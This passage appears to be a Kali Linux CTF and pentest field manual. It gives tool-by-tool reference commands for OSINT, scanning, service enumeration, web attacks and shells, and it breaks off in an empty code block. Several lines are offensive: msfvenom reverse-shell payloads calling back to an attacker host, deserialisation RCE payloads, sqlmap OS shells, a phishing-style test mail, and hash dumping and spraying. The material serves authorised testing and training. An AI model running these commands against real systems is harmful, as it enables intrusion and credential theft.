# Kali CTF and pentest field manual

853 security packages providing 2063 commands, plus the tools you installed outside apt. Versions are from this machine's package database on 2027-01-01 (Kali 2026.4). Use these tools only on systems you own or have written permission to test.

## Set your variables once
Every example uses these names. Export them in your shell and you can paste commands unchanged, or fill in the boxes at the top of the HTML version. A few examples also use `$GW` (gateway), `$BSSID` (access point) and `$TENANT` (Entra ID tenant): replace those by hand.
```
export IP=10.10.11.5 DOM=box.htb DC=10.10.11.5 URL=http://box.htb LHOST=10.10.14.2 U=user P='password' NTHASH=
```
## Where this fits in the CPTS methodology
The methodology says what to do next; this manual says how to run the tool. Check the machine first with `bash automation/toolcheck.sh`.

| You are at | Methodology file | Sections here |
|---|---|---|
| Scanning and service enumeration | [enumeration-methodology.md](enumeration-methodology.md) | 2, 3 and 4 |
| Web foothold | [web-methodology.md](web-methodology.md) | 5 |
| Known application | [attacking-common-applications.md](attacking-common-applications.md) | 5 and 6 |
| Shells and payloads | [shells-and-payloads.md](shells-and-payloads.md) | 6 |
| Spraying and cracking | [login-brute-forcing.md](login-brute-forcing.md), [password-cracking.md](password-cracking.md) | 7 |
| Active Directory | [active-directory-methodology.md](active-directory-methodology.md), [bloodhound-guide.md](bloodhound-guide.md) | 8 |
| Privilege escalation | [linux-methodology.md](linux-methodology.md), [windows-methodology.md](windows-methodology.md) | 9 |
| Pivoting and transfers | [tunneling-pivoting.md](tunneling-pivoting.md), [file-transfers.md](file-transfers.md) | 10 |
| Reporting | [reporting/README.md](reporting/README.md) | 25 |

The two use different names for the same values: `$IP` is `<TARGET>` or `<IP>`, `$DC` is `<DC_IP>`, `$DOM` is `<DOMAIN>`, `$U` is `<USER>`, `$P` is `<PASSWORD>` or `<PASS>`, `$NTHASH` is `<NT_HASH>` and `$LHOST` is `<ATTACKER_IP>`.
## Playbook A: a typical HTB machine
1. **Connect.** `sudo openvpn "$HOME/lab.ovpn"`, then read your address with `ip -br a show tun0`.
2. **Scan.** `sudo nmap -p- --min-rate 5000 -Pn -n -oA all $IP`, then `-sCV` on the open ports. Start the UDP scan in a second tab.
3. **Names.** Add each host name you see (redirects, certificates, SMB banner) to `/etc/hosts`, then fuzz for vhosts with **ffuf**.
4. **Enumerate each service.** Use the port table below. Try anonymous access and default credentials before exploits.
5. **Foothold.** Exact version → `searchsploit`, or a web bug found in Burp or Caido. Catch the shell with `penelope 4444`.
6. **Loot.** Configs, databases, history files, `.git`. Try every password on every user.
7. **Escalate.** `id`, `sudo -l`, SUID, cron, local ports, then linPEAS and pspy.
8. **Write up.** Save each command and its output as you go.
## Playbook B: Active Directory
1. **No credentials.** `nxc smb $IP -u '' -p '' --shares` → `--rid-brute` for users → `kerbrute userenum` → AS-REP roast with `impacket-GetNPUsers`.
2. **First credential.** Shares, `impacket-GetUserSPNs` (Kerberoast), `certipy-ad find -vulnerable`, and BloodHound collection. Run all four, always.
3. **Read the graph.** In BloodHound, mark your user as owned and look for outbound control. Abuse ACLs with **bloodyad**.
4. **Lateral movement.** Test each secret with `nxc smb` and `nxc winrm`; **evil-winrm** when it says Pwn3d.
5. **Domain Admin.** `impacket-secretsdump -just-dc`, then pass the hash.
## Playbook C: challenge categories
| Category | First three moves | Then |
|---|---|---|
| Web | Read the source → proxy the app → list every input | Sections 5 and 6 |
| Reversing | `file` + `strings` → `diec` → Ghidra | Section 12 |
| Pwn | `pwn checksec` → find the crash → offset with `pwn cyclic` | Section 13 |
| Crypto | Identify the scheme → list what you know → look for the misuse | Section 14 |
| Stego | `exiftool` → `binwalk` → `steghide` | Section 14 |
| Forensics | `file` → right tool for the type → timeline | Section 15 |
| Hardware / radio | Identify the capture format → decode → interpret | Sections 18 and 19 |
## Port to tool
| Port | Service | First command |
|---|---|---|
| 21 | FTP | `nxc ftp $IP -u anonymous -p ''` |
| 22 | SSH | Note the version; come back when you have credentials |
| 25 | SMTP | `smtp-user-enum -M VRFY -U users.txt -t $IP` |
| 53 | DNS | `dig axfr @$IP $DOM` |
| 69/udp | TFTP | `tftp $IP -c get backup.cfg` |
| 80, 443 | HTTP(S) | `whatweb $URL`, then ffuf |
| 88 | Kerberos | It is a domain controller: Playbook B |
| 111, 2049 | NFS | `nxc nfs $IP --shares` |
| 139, 445 | SMB | `nxc smb $IP -u '' -p '' --shares` |
| 161/udp | SNMP | `snmpwalk -v2c -c public $IP` |
| 389, 636 | LDAP | `nxc ldap $IP -u '' -p '' --users` |
| 500/udp | IPsec | `sudo ike-scan -A $IP` |
| 1433 | MSSQL | `impacket-mssqlclient $U:$P@$IP -windows-auth` |
| 1521 | Oracle | `odat all -s $IP -p 1521` |
| 3306 | MySQL | `mariadb -h $IP -u root --skip-ssl` |
| 3389 | RDP | `nxc rdp $IP -u $U -p $P` |
| 5060/udp | SIP | `svmap $IP` |
| 5985 | WinRM | `evil-winrm -i $IP -u $U -p $P` |
| 27017 | MongoDB | `mongodump --host $IP --port 27017` |
## Tools added on 1 January 2027
| Tool | Used for | First command |
|---|---|---|
| Volatility 3 | Memory forensics; downloads Windows symbols on first use | `vol -f mem.raw windows.pslist` |
| stegseek | Very fast steghide cracking | `stegseek image.jpg /usr/share/wordlists/rockyou.txt` |
| zsteg | PNG and BMP LSB stego | `zsteg -a image.png` |
| z3 | Constraint solving | `python3 -c "from z3 import *"` |
| SageMath | Serious crypto maths | `sage` |
| gmpy2 | Fast big integers for RSA | `python3 -c "import gmpy2"` |
| angr | Symbolic execution, in its own environment | `angr-python solve.py` |
| pwndbg | Alternative to gef; both can stay installed | `pwndbg ./chall` |
| one_gadget | One-shot shells in libc | `one_gadget libc.so.6` |
| seccomp-tools | Reads seccomp filters | `seccomp-tools dump ./chall` |
| Frida | Runtime hooking | `frida-trace -i strcmp ./chall` |
| gdb-multiarch, ARM libc | Debugging ARM and MIPS binaries | `qemu-arm -L /usr/arm-linux-gnueabihf ./chall` |
| faketime | Kerberos clock skew for one command | `faketime -f '+7h' impacket-GetUserSPNs $DOM/$U:$P -dc-ip $DC` |
| ntpdate | Kerberos clock skew for the whole system | `sudo ntpdate $DC` |
| jwt_tool | JWT attacks | `jwt_tool TOKEN -C -d /usr/share/wordlists/rockyou.txt` |
| ysoserial | Java deserialisation payloads | `ysoserial CommonsCollections6 'id' > p.bin` |
| RsaCtfTool | Automated weak-RSA attacks | `RsaCtfTool --publickey key.pem --private` |

The last three, angr and pwndbg live in `~/.local/share/ctf-tools`; their commands are in `~/.local/bin`.
## Installed but broken here
Each of these crashed when asked for its help text on this machine.
| Command | Problem | Fix |
|---|---|---|
| `plaso-*` | Library conflict (`TIME_ZONE_INFORMATION` defined twice) | You already have the newest Kali version, so wait for an update or use Plaso's Docker image |
| `ftestd` | Perl module Net::PcapUtils is missing | Not packaged in Kali; `sudo cpan Net::PcapUtils` |
| `ubertooth-btbr`, `wmdb`, `msf-makeiplist`, `responder-BrowserListener` | Missing modules or packaging faults | Rarely needed; the main tools of these packages are not affected |
## Kali quirks worth knowing
- **Names differ from tutorials:** `certipy-ad`, `httpx-toolkit`, `impacket-*`, `bloodyad`, `plaso-*`, `atk6-*`. Plain `httpx` is a different program (the Python HTTP client).
- **Some commands only open a folder:** `webshells`, `pspy-binaries`, `chisel-common-binaries`, `windows-binaries` and similar print where the files are.
- **`python3-pycryptodome` imports as `Cryptodome`,** not `Crypto`. Change the import in borrowed scripts.
- **hashcat uses an NVIDIA GPU** through CUDA, so use it before john for fast hashes.
- **`amass` downloads data on its first run,** using sudo, whatever arguments you give it.
- **CTFs and real engagements differ.** On a client network, stay within the written scope, keep scan rates low, check the lockout policy before spraying, and log what you run.


## 1. OSINT and passive recon

Learn about a target without touching it. In CTFs this phase is usually short (a domain name, an employee name, a leaked repo). On a real engagement it decides the scope. Start with **theHarvester**, **amass** and **subfinder**; use **sherlock** for usernames.

### theharvester
Emails, names, subdomains from public sources.

```bash
theHarvester -d $DOM -b crtsh,duckduckgo -l 200
```

### amass
Deep subdomain enumeration and asset mapping. **The first run downloads several hundred MB with sudo**, even for -h.

```bash
amass enum -d $DOM
```

### subfinder
Fast passive subdomain discovery.

```bash
subfinder -d $DOM -silent -o subs.txt
```

### assetfinder
Quick related-domain finder.

```bash
assetfinder -subs-only $DOM
```

### findomain
Subdomains via certificate transparency and APIs.

```bash
findomain -t $DOM
```

### sublist3r
Older search-engine subdomain finder.

```bash
sublist3r -d $DOM -o subs.txt
```

### certgraph
Crawls certificate alternate names to find sibling hosts.

```bash
certgraph $DOM
```

### getallurls
Known URLs from Wayback, OTX and others (gau)

```bash
getallurls $DOM > urls.txt
```

### waybackpy
Wayback Machine snapshots from the CLI.

```bash
waybackpy --url https://$DOM --known_urls
```

### recon-ng
Modular OSINT console, works like Metasploit.

```bash
recon-ng
marketplace install all   # inside the console
```

### spiderfoot
Automated OSINT with a web UI.

```bash
spiderfoot -l 127.0.0.1:5001
```

### maltego, maltego-teeth
Graph-based link analysis (GUI); Teeth adds offensive transforms.

```bash
maltego
```

### maryam
OWASP modular OSINT framework.

```bash
maryam
```

### sn0int
Semi-automatic OSINT framework with a package manager.

```bash
sn0int
```

### osrframework
Username, mail, phone and domain lookups.

```bash
usufy -n johndoe
mailfy -n johndoe
```

### sherlock
Finds a username across hundreds of sites.

```bash
sherlock johndoe
```

### tookie-osint
Social-account finder.

```bash
tookie-osint -u johndoe
```

### instaloader
Downloads public Instagram content and metadata.

```bash
instaloader profile_name
```

### email2phonenumber
Phone number OSINT from an email address.

```bash
email2phonenumber -h
```

### h8mail
Email breach lookup, including local dumps.

```bash
h8mail -t user@$DOM
```

### emailharvester
Collects a domain's addresses from search engines.

```bash
emailharvester -d $DOM
```

### inspy
LinkedIn employee and technology enumeration.

```bash
inspy -h
```

### linkedin2username
Builds username lists from a company's LinkedIn page.

```bash
linkedin2username -c company-name
```

### metagoofil
Finds and downloads public documents for metadata.

```bash
metagoofil -d $DOM -t pdf,docx -l 50 -n 20 -o docs/
```

### goofile
Searches a domain for one file type.

```bash
goofile -d $DOM -f pdf
```

### exiflooter
Finds geolocation in images at a URL or folder.

```bash
exiflooter -i photo.jpg
```

### reconspider
OSINT on IPs, emails, sites and organisations.

```bash
reconspider
```

### finalrecon
All-in-one web recon: headers, whois, DNS, crawl.

```bash
finalrecon --full --url https://$DOM
```

### dmitry
Whois, subdomains, emails and ports in one go.

```bash
dmitry -winse $DOM
```

### twofi
Wordlist from Twitter search terms (its API has changed, expect breakage)

```bash
twofi -h
```

### whois
Domain and IP registration data; also ships mkpasswd.

```bash
whois $DOM
```

### bing-ip2hosts
Hostnames that share an IP, via Bing.

```bash
bing-ip2hosts $IP
```

### hosthunter
Hostnames from IPs using certificates and more.

```bash
hosthunter targets.txt
```

### gitxray
OSINT on GitHub repos and contributors.

```bash
gitxray -r https://github.com/org/repo
```

### trufflehog
Finds and verifies secrets in git history.

```bash
trufflehog git file://./repo
```

### gitleaks
Regex and entropy secret scanning of repos.

```bash
gitleaks detect -s ./repo -v
```

### dumpsterdiver
Hunts for hardcoded secrets in large file sets.

```bash
DumpsterDiver -p ./loot -s
```

### urlcrazy
Generates and tests typo domains.

```bash
urlcrazy $DOM
```

### dnstwist
Look-alike domain detection.

```bash
dnstwist -r $DOM
```

### zonedb
Offline database of public DNS zones.

```bash
zonedb com
```

## 2. DNS

DNS often gives a CTF its virtual host names. When port 53 is open, try a zone transfer first: it costs one command and can reveal everything. Add each name you find to `/etc/hosts`.

### bind9-dnsutils
dig, nslookup, nsupdate: the core DNS clients.

```bash
dig axfr @$IP $DOM
dig any $DOM @$IP +noall +answer
```

### dnsrecon
Standard records, AXFR, brute force, reverse ranges.

```bash
dnsrecon -d $DOM -n $IP -t std,axfr
dnsrecon -r 10.10.10.0/24 -n $IP
```

### dnsenum
Records, AXFR and brute force together.

```bash
dnsenum --dnsserver $IP -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt $DOM
```

### fierce
Finds non-contiguous IP space and subdomains.

```bash
fierce --domain $DOM --dns-servers $IP
```

### dnsx
Fast bulk resolver and record prober.

```bash
dnsx -l subs.txt -a -resp
```

### massdns
Very fast bulk resolution.

```bash
massdns -r resolvers.txt -t A -o S subs.txt
```

### altdns
Permutes known subdomains into new guesses.

```bash
altdns -i subs.txt -o perms.txt -w words.txt
```

### dnsgen
Same idea as altdns; pipe the result to a resolver.

```bash
dnsgen subs.txt | massdns -r resolvers.txt -t A -o S
```

### dnsmap
Simple built-in subdomain brute forcer.

```bash
dnsmap $DOM
```

### dnstracer
Follows the delegation chain to the source.

```bash
dnstracer $DOM
```

### dnswalk
Zone consistency checker (note the trailing dot)

```bash
dnswalk $DOM.
```

### subjack
Checks for subdomain takeover.

```bash
subjack -w subs.txt -t 50 -ssl
```

### hostsman
Edits /etc/hosts from the CLI.

```bash
sudo hostsman -i box.htb:$IP
```

## 3. Host discovery and port scanning

The habit that matters: scan **all** TCP ports quickly, then run scripts and version detection only on what is open. Add a top-ports UDP scan in the background, because SNMP, TFTP and IKE hide there.

### nmap, ndiff
The reference scanner, with NSE scripts; ndiff compares two scans.

```bash
sudo nmap -p- --min-rate 5000 -Pn -n -oA all $IP
sudo nmap -sCV -p 22,80,445 -oA detail $IP
sudo nmap -sU --top-ports 50 $IP
nmap --script vuln -p 445 $IP
```

### rustscan
Finds open ports in seconds, then hands over to nmap.

```bash
rustscan -a $IP --ulimit 5000 -- -sCV
```

### masscan
Internet-speed SYN scanner; keep the rate low over a VPN.

```bash
sudo masscan -p1-65535 --rate 1000 -e tun0 $IP
```

### naabu
Fast port scanner that chains with httpx and nuclei.

```bash
naabu -host $IP -p - -silent
```

### autorecon
Scans, then runs the right enumerator for each service.

```bash
sudo autorecon $IP -o results/
```

### legion
GUI that automates scanning and follow-up tools.

```bash
sudo legion
```

### nmapsi4, zenmap
Graphical front ends for nmap.

```bash
zenmap
```

### dscan
Wrapper that splits up large nmap jobs.

```bash
dscan -h
```

### unicornscan
Asynchronous TCP/UDP scanner.

```bash
sudo unicornscan -mT $IP:1-1000
```

### pnscan
Multithreaded TCP scanner.

```bash
pnscan 10.10.10.0/24 80
```

### knocker
Basic TCP connect scanner.

```bash
knocker -H $IP -SP 1 -EP 1024
```

### amap
Identifies services on unusual ports.

```bash
amap -bqv $IP 8443
```

### netscanner
Terminal UI for network scanning.

```bash
sudo netscanner
```

### arp-scan
Best discovery on a local segment.

```bash
sudo arp-scan -I eth0 --localnet
```

### netdiscover
Active or fully passive ARP discovery.

```bash
sudo netdiscover -i eth0 -r 192.168.1.0/24
sudo netdiscover -p -i eth0
```

### arping
ARP-level ping.

```bash
sudo arping -c 3 -I eth0 192.168.1.1
```

### fping
Ping sweep.

```bash
fping -asgq 10.10.10.0/24
```

### hping3
Crafts TCP/UDP/ICMP packets to test firewalls.

```bash
sudo hping3 -S -p 80 -c 3 $IP
```

### nextnet
Finds hosts with several interfaces (pivot points)

```bash
nextnet 10.10.10.0/24
```

### nbtscan, nbtscan-unixwiz
NetBIOS name sweep.

```bash
nbtscan -r 10.10.10.0/24
```

### p0f
Passive OS fingerprinting.

```bash
sudo p0f -i eth0
```

### traceroute
Path discovery.

```bash
traceroute -T -p 443 $IP
```

### 0trace
Traceroute inside an existing TCP connection.

```bash
sudo 0trace.sh eth0 $IP 80
```

### intrace
Same idea as 0trace, more interactive.

```bash
sudo intrace -h $IP
```

### firewalk
Works out which ports a gateway forwards.

```bash
sudo firewalk -S1-1024 -i eth0 $GW $IP
```

### fragrouter
Fragments traffic to test an IDS.

```bash
fragrouter -h
```

### ftester
Firewall and IDS rule tester.

```bash
ftest
```

### lbd
Detects load balancers.

```bash
lbd $DOM
```

### ike-scan
Finds IPsec VPNs; aggressive mode leaks a crackable PSK hash.

```bash
sudo ike-scan -M $IP
sudo ike-scan -A -Ppsk.txt $IP
psk-crack -d /usr/share/wordlists/rockyou.txt psk.txt
```

### netmask, whatmask
Netmask and CIDR conversion.

```bash
netmask -c 10.0.0.0:10.0.3.255
whatmask 10.0.0.0/22
```

### irpas
Old routing-protocol suite (CDP, HSRP, IGRP)

```bash
sudo cdp -h
```

### thc-ipv6
IPv6 attack suite, all commands start with atk6-.

```bash
sudo atk6-alive6 eth0
atk6-dnsdict6 $DOM
```

### ipv6toolkit
IPv6 assessment tools.

```bash
sudo scan6 -i eth0 -L
```

### sctpscan
SCTP discovery (telecom networks)

```bash
sctpscan -h
```

### ivre
Stores and explores scan results in a database.

```bash
ivre help
```

### cisco-torch, cisco-auditing-tool, cisco-ocs
Legacy Cisco scanners: fingerprints and default credentials.

```bash
cisco-torch -A $IP
CAT -h $IP
```

### cisco-global-exploiter
Old Cisco exploits collection.

```bash
cge.pl
```

### copy-router-config, perl-cisco-copyconfig
Pulls a Cisco config over SNMP with a write community.

```bash
copy-router-config.pl $IP $LHOST private
```

### sara
MikroTik RouterOS security inspector.

```bash
sara -h
```

## 4. Service enumeration

Work through open ports one by one. For each: anonymous access, default credentials, version, then known exploits. Write down every username you see, because it feeds the password phase.

### ipmitool
Queries server management controllers (UDP 623)

```bash
ipmitool -I lanplus -H $IP -U ADMIN -P ADMIN user list
```

### knockd
Port knocking client.

```bash
knock $IP 7000 8000 9000
```

### etcd-client
Reads the Kubernetes key store (2379)

```bash
etcdctl --endpoints=http://$IP:2379 get / --prefix --keys-only
```

### netexec
**The** network Swiss army knife: SMB, LDAP, WinRM, MSSQL, SSH, FTP, RDP and more.

```bash
nxc smb $IP -u '' -p '' --shares
nxc smb $IP -u guest -p '' --rid-brute
nxc smb $IP -u $U -p $P --shares
nxc winrm $IP -u $U -H $NTHASH
```

### crackmapexec
Predecessor of netexec; use nxc instead.

```bash
crackmapexec smb $IP
```

### smbclient
Browse SMB shares; the package also has rpcclient.

```bash
smbclient -L //$IP -N
smbclient //$IP/share -U "$U%$P"
rpcclient -U "" -N $IP
```

### smbmap
Share permissions, recursion and search.

```bash
smbmap -H $IP -u $U -p $P -r
```

### enum4linux-ng
Users, groups, shares and policy from SMB/RPC.

```bash
enum4linux-ng -A $IP
```

### enum4linux
The original version; prefer -ng.

```bash
enum4linux -a $IP
```

### snaffler-ng
Finds credentials and sensitive files in shares.

```bash
snaffler -h
```

### ridenum
RID cycling over a null session.

```bash
ridenum $IP 500 2000
```

### polenum
Password policy; check it before you spray.

```bash
polenum $U:$P@$IP
```

### cifs-utils
Mounts SMB shares.

```bash
sudo mount -t cifs //$IP/share /mnt -o username=$U,password=$P
```

### samba, samba-common-bin
Run your own SMB server; also net, nmblookup and winexe.

```bash
nmblookup -A $IP
net rpc group members "Domain Admins" -U "$U%$P" -S $IP
```

### snmp
snmpwalk and friends.

```bash
snmpwalk -v2c -c public $IP
snmpwalk -v2c -c public $IP 1.3.6.1.2.1.25.4.2.1.5   # process arguments, often holds passwords
```

### onesixtyone
Community string brute force.

```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt $IP
```

### snmpcheck
Readable SNMP report.

```bash
snmp-check $IP -c public
```

### snmpenum, braa
SNMP table dump; braa is a mass scanner.

```bash
braa public@$IP:.1.3.6.*
```

### smtp-user-enum
Users through VRFY, EXPN or RCPT.

```bash
smtp-user-enum -M VRFY -U users.txt -t $IP
```

### ismtp
SMTP user enumeration and relay testing.

```bash
ismtp -h
```

### swaks
Sends test mail with full control; good for phishing-style boxes.

```bash
swaks --to bob@$DOM --from it@$DOM --server $IP --header "Subject: hi" --body "http://$LHOST/"
```

### sendemail
Lightweight mail sender.

```bash
sendEmail -f a@$DOM -t b@$DOM -u subj -m body -s $IP:25
```

### mxcheck
Mail server security check.

```bash
mxcheck -h
```

### ident-user-enum
Which user owns a TCP service, through ident.

```bash
ident-user-enum $IP 22 80 445
```

### tftp-hpa
TFTP client: no login and no listing, so guess names.

```bash
tftp $IP -c get backup.cfg
```

### default-mysql-server, mariadb-client-core
MySQL/MariaDB server and client.

```bash
mariadb -h $IP -u root -p --skip-ssl
```

### mongo-tools
Dump MongoDB.

```bash
mongodump --host $IP --port 27017 -o dump/
```

### odat
Oracle: SIDs, credentials, file access, RCE.

```bash
odat all -s $IP -p 1521
```

### sidguesser, oscanner, tnscmd10g
Older Oracle listener tools.

```bash
sidguess -i $IP -d sids.txt
oscanner -s $IP
tnscmd10g version -h $IP
```

### mssqlpwner, sqsh
MSSQL enumeration and linked-server attacks; sqsh is a plain SQL client.

```bash
mssqlpwner $DOM/$U:$P@$IP enumerate
```

### sqldict
Windows GUI dictionary attack for SQL Server.

```bash
sqldict
```

### dbeaver
GUI client for almost any database.

```bash
dbeaver
```

### sqlitebrowser
SQLite GUI.

```bash
sqlitebrowser app.db
```

### mdbtools
Reads Access .mdb files.

```bash
mdb-tables file.mdb
mdb-export file.mdb Users
```

### freerdp-x11
RDP client, supports pass-the-hash.

```bash
xfreerdp /v:$IP /u:$U /p:$P /cert:ignore /dynamic-resolution /drive:x,.
```

### rdesktop
Older RDP client.

```bash
rdesktop $IP
```

### sslscan, sslyze, testssl.sh, tlssled
TLS audits; certificates also leak host names.

```bash
sslscan $IP:443
testssl https://$DOM
sslyze $DOM
```

### ssldump
Decodes TLS handshakes.

```bash
sudo ssldump -i eth0 port 443
```

### qsslcaudit
Tests how TLS *clients* validate certificates.

```bash
qsslcaudit -h
```

### heartleech, hb-honeypot
Heartbleed tester and honeypot.

```bash
heartleech $IP --scan
```

### changeme
Default credential scanner.

```bash
changeme $IP
```

### termineter
Smart meter (C12.18/19) testing.

```bash
termineter
```

## 5. Web applications

The most common entry point. Order of work: read the site in a proxy → fingerprint → vhosts and directories → parameters → test each input. Slow down before launching scanners; the bug is usually visible in the requests.

### burpsuite, burp-pro
Main intercepting proxy: Repeater, Intruder, Decoder. A second copy is in ~/BurpSuite.

```bash
burpsuite
~/BurpSuite/BurpSuite
```

### caido, caido-cli
Modern, light alternative to Burp.

```bash
caido
```

### zaproxy
Free proxy with a strong automatic scanner.

```bash
zaproxy
```

### mitmproxy
Scriptable proxy in the terminal.

```bash
mitmproxy -p 8081
mitmdump -s script.py
```

### proxify
CLI proxy for capture and replay.

```bash
proxify -o logs
```

### whatweb
Technology fingerprint.

```bash
whatweb -a 3 $URL
```

### httpx-toolkit
Probes many hosts: status, title, tech.

```bash
httpx-toolkit -l subs.txt -sc -title -td
```

### httprobe
Which hosts speak HTTP(S)

```bash
cat subs.txt | httprobe
```

### wafw00f
Identifies a WAF.

```bash
wafw00f $URL
```

### wig, httprint
Other fingerprinting tools.

```bash
wig $URL
```

### humble
Explains missing or weak HTTP headers.

```bash
humble -u $URL
```

### ffuf
**Primary fuzzer**: directories, vhosts, parameters.

```bash
ffuf -u $URL/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -ac
ffuf -u http://$IP/ -H "Host: FUZZ.$DOM" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -ac
ffuf -request req.txt -request-proto http -w /usr/share/seclists/Fuzzing/special-chars.txt
```

### feroxbuster
Fast **recursive** content discovery.

```bash
feroxbuster -u $URL -x php,txt,bak -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt
```

### gobuster
Directory, DNS and vhost modes.

```bash
gobuster dir -u $URL -w /usr/share/wordlists/dirb/common.txt -x php,txt
gobuster vhost -u http://$DOM --append-domain -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

### dirsearch
Content discovery with good defaults.

```bash
dirsearch -u $URL -e php,html
```

### dirb, dirbuster
Classic brute forcers (CLI and GUI)

```bash
dirb $URL
```

### wfuzz
Older flexible fuzzer.

```bash
wfuzz -c --hc 404 -w /usr/share/wordlists/dirb/common.txt $URL/FUZZ
```

### arjun, paramspider
Finds hidden parameters; ParamSpider mines them from web archives.

```bash
arjun -u $URL/page.php
```

### katana
Crawler that understands JavaScript.

```bash
katana -u $URL -jc -d 3
```

### gospider, hakrawler, photon, colly
Other crawlers.

```bash
gospider -s $URL -d 2
echo $URL | hakrawler
photon -u $URL
```

### httrack
Mirrors a whole site.

```bash
httrack $URL -O mirror/
```

### parsero, robotstxt
robots.txt auditing.

```bash
parsero -u $URL
```

### uro, qsreplace
URL list clean-up and parameter replacement.

```bash
cat urls.txt | uro | qsreplace 'PAYLOAD'
```

### nuclei
Template-based scanner for known CVEs and mistakes.

```bash
nuclei -u $URL -severity medium,high,critical
```

### nikto
Classic server misconfiguration scan.

```bash
nikto -h $URL
```

### wapiti, skipfish, uniscan, watobo
General web vulnerability scanners.

```bash
wapiti -u $URL
skipfish -o out/ $URL
```

### wpscan
WordPress: plugins, themes, users, passwords.

```bash
wpscan --url $URL -e ap,u --plugins-detection aggressive
wpscan --url $URL -U admin -P /usr/share/wordlists/rockyou.txt
```

### wpprobe
Fast, stealthier WordPress plugin detection.

```bash
wpprobe scan -u $URL
```

### joomscan, cmseek
Joomla scanner; CMSeeK detects 180+ CMSs.

```bash
joomscan -u $URL
cmseek -u $URL
```

### sqlmap
Automated SQL injection. Save the request from Burp, then feed it in.

```bash
sqlmap -r req.txt --batch --level 3 --risk 2
sqlmap -r req.txt --batch -D app -T users --dump
sqlmap -r req.txt --os-shell
```

### jsql-injection, sqlninja, sqlsus, sqlmc
Alternatives: GUI, MSSQL, MySQL and mass checking.

```bash
jsql
```

### commix
OS command injection.

```bash
commix -r req.txt --batch
```

### sstimap, tinja
Server-side template injection.

```bash
sstimap -u "$URL/?name=test"
tinja url -u "$URL/?name=test"
```

### dalfox, xsstrike, xsser
XSS discovery.

```bash
dalfox url "$URL/?q=1"
xsstrike -u "$URL/?q=1"
```

### xsrfprobe
CSRF audit.

```bash
xsrfprobe -u $URL
```

### crlfuzz
CRLF injection.

```bash
crlfuzz -u $URL
```

### web-cache-vulnerability-scanner
Web cache poisoning.

```bash
wcvs -u $URL
```

### dotdotpwn
Path traversal fuzzer.

```bash
dotdotpwn -m http -h $IP
```

### shellfire
Exploitation shell for LFI, RFI and command injection.

```bash
shellfire
```

### padbuster
Padding oracle: decrypt or forge CBC cookies.

```bash
padbuster $URL/ COOKIEVALUE 8 -cookies "auth=COOKIEVALUE" -encoding 0
```

### phpggc
PHP unserialize gadget chains.

```bash
phpggc -l
phpggc -b Monolog/RCE1 system id
```

### davtest, cadaver
WebDAV: test uploads, then use as a client.

```bash
davtest -url $URL/webdav
cadaver $URL/webdav
```

### apache-users
Users through Apache UserDir.

```bash
apache-users -h $IP -l users.txt -p 80 -s 0 -e 403 -t 10
```

### jwt_tool
Tests and forges JSON Web Tokens.

```bash
jwt_tool TOKEN -M at -t $URL -rh "Authorization: Bearer TOKEN"
jwt_tool TOKEN -C -d /usr/share/wordlists/rockyou.txt
```

### ysoserial
Java deserialisation payloads.

```bash
ysoserial CommonsCollections6 "id" > p.bin
```

### git-dumper
Downloads an exposed .git folder.

```bash
git-dumper $URL/.git/ loot-git
```

### jboss-autopwn
Old JBoss JMX console exploits.

```bash
jboss-linux $IP 8080
```

### beef-xss
Hooks browsers through XSS.

```bash
sudo beef-xss
```

### websploit
Small web exploitation framework.

```bash
websploit
```

### hurl
Encode and decode URL, base64, hex.

```bash
hURL -B "text"
hURL -b "dGV4dA=="
```

### eyewitness, gowitness, cutycapt, witnessme
Screenshots of many web hosts.

```bash
gowitness scan file -f urls.txt
eyewitness -f urls.txt --web
```

### paros, webscarab, owasp-mantra-ff
Historic proxies and browser; Burp or Caido replace them.

```bash
paros
```

### siege
Load testing (only on systems you own)

```bash
siege --help
```

### apache2, php, php-mysql
Local web server for hosting payloads or testing PHP.

```bash
php -S 0.0.0.0:8000
```

### chromium
Browser; useful with a proxy flag.

```bash
chromium --proxy-server=127.0.0.1:8080
```

### rebind
DNS rebinding attack server.

```bash
sudo dns-rebind -h
```

### rev-proxy-grapher
Draws reverse-proxy topology.

```bash
rev-proxy-grapher -h
```

### hexstrike-ai
MCP server that lets an AI client drive security tools.

```bash
hexstrike_server --help
```

## 6. Exploits, payloads and shells

Match the **exact version** first, then read the exploit before you run it. Keep one shell handler you know well (penelope or `rlwrap nc`).

### exploitdb
Offline Exploit-DB search.

```bash
searchsploit apache 2.4.49
searchsploit -m 50383
searchsploit --nmap detail.xml
```

### exploitdb-bin-sploits, exploitdb-papers
Compiled exploits and papers for Exploit-DB.

```bash
exploitdb-papers
```

### getsploit, pompem, sploitscan, patchleaks
Online exploit and CVE lookups; PatchLeaks shows the patched code.

```bash
getsploit wordpress 5
sploitscan CVE-2021-41773
```

### metasploit-framework
Exploit framework, payload generator and handler.

```bash
msfconsole -q
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f elf -o s.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=4444 -f exe -o s.exe
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST tun0; run"
```

### msfpc
Shortcut wrapper for msfvenom.

```bash
msfpc windows tun0 4444
```

### armitage, teamsploit
Team front ends for Metasploit.

```bash
sudo armitage
```

### metasploitmcp
MCP server for Metasploit.

```bash
metasploitmcp --help
```

### framework2
Historic Metasploit 2.

```bash
framework2
```

### pocsuite3
PoC framework with many public checks.

```bash
pocsuite -r poc.py -u $URL --verify
```

### routersploit
Exploits for routers and embedded devices.

```bash
routersploit
```

### penelope
**Recommended handler**: upgrades the TTY by itself, handles uploads.

```bash
penelope 4444
```

### ncat, netcat-traditional
Netcat. ncat has TLS; nc.traditional has -e.

```bash
rlwrap nc -lvnp 4444
ncat --ssl -lvnp 4444
```

### socat
Relay for anything; gives a full TTY.

```bash
socat file:`tty`,raw,echo=0 tcp-listen:4444
```

### pwncat, koi
Other shell handlers.

```bash
pwncat -l 4444
```

### cryptcat, sbd, dbd
Encrypted netcat clones.

```bash
sbd -l -p 4444 -k secret
```

### webshells, laudanum, htshells, jsp-file-browser, b374k
Web shells to upload; edit the IP first.

```bash
